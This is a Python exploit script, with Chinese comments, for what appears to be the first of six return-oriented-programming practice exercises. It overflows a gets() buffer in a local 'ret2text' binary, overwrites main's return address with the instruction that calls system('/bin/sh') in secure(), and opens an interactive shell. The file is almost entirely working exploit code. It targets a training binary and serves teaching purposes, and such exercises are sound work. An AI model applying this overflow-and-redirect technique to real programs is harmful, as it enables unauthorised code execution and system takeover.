#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
exp_ret2text.py —— 第 1 题：把 main 的返回地址改成 secure() 里的 system("/bin/sh")

栈布局：
    [ 100 字节的 s ][ 填充 ][ saved ebp ][ main 返回地址 ]
                    ^pad                          ^改成 target
"""
import sys
from common_rop import *

banner("[1/6] ret2text —— 代码段自带 system('/bin/sh')")

BIN = target("ret2text")
elf = ELF(BIN, checksec=False)

print(f"[*] 目标二进制 : {BIN}")
print(f"[*] 保护情况   : {elf.checksec() if isinstance(elf.checksec(), str) else elf.checksec()}")

# --- 1. 量偏移 ------------------------------------------------------------
off = pad(elf, "vuln", "gets")
print(f"[*] ebp - s    = {hx(off)}  ({off} 字节)")
print(f"[*] 覆盖到返回地址需要 {off + 4} 字节填充")

# --- 2. 找目标 ------------------------------------------------------------
target_addr = prev_before_call(elf, "secure", "system")
print(f"[*] secure()   = {hx(elf.symbols['secure'])}")
print(f"[*] call system 前的参数布置指令 = {hx(target_addr)}   <== 跳这里")
print(f"[*] /bin/sh    = {hx(find_cstr(elf, b'/bin/sh'))}   (整串匹配，避开提示语里的子串)")

# --- 3. 打 -----------------------------------------------------------------
payload = b"A" * (off + 4) + p32(target_addr)
print(f"[*] payload 长度 = {len(payload)}")
print(f"[*] payload      = {payload[:off+4].decode()} | {p32(target_addr).hex()}")

io = process(BIN)
print(io.recvline().decode(errors="replace").strip())
deliver(io, payload)
interactive_or_exit(io, sys.argv)
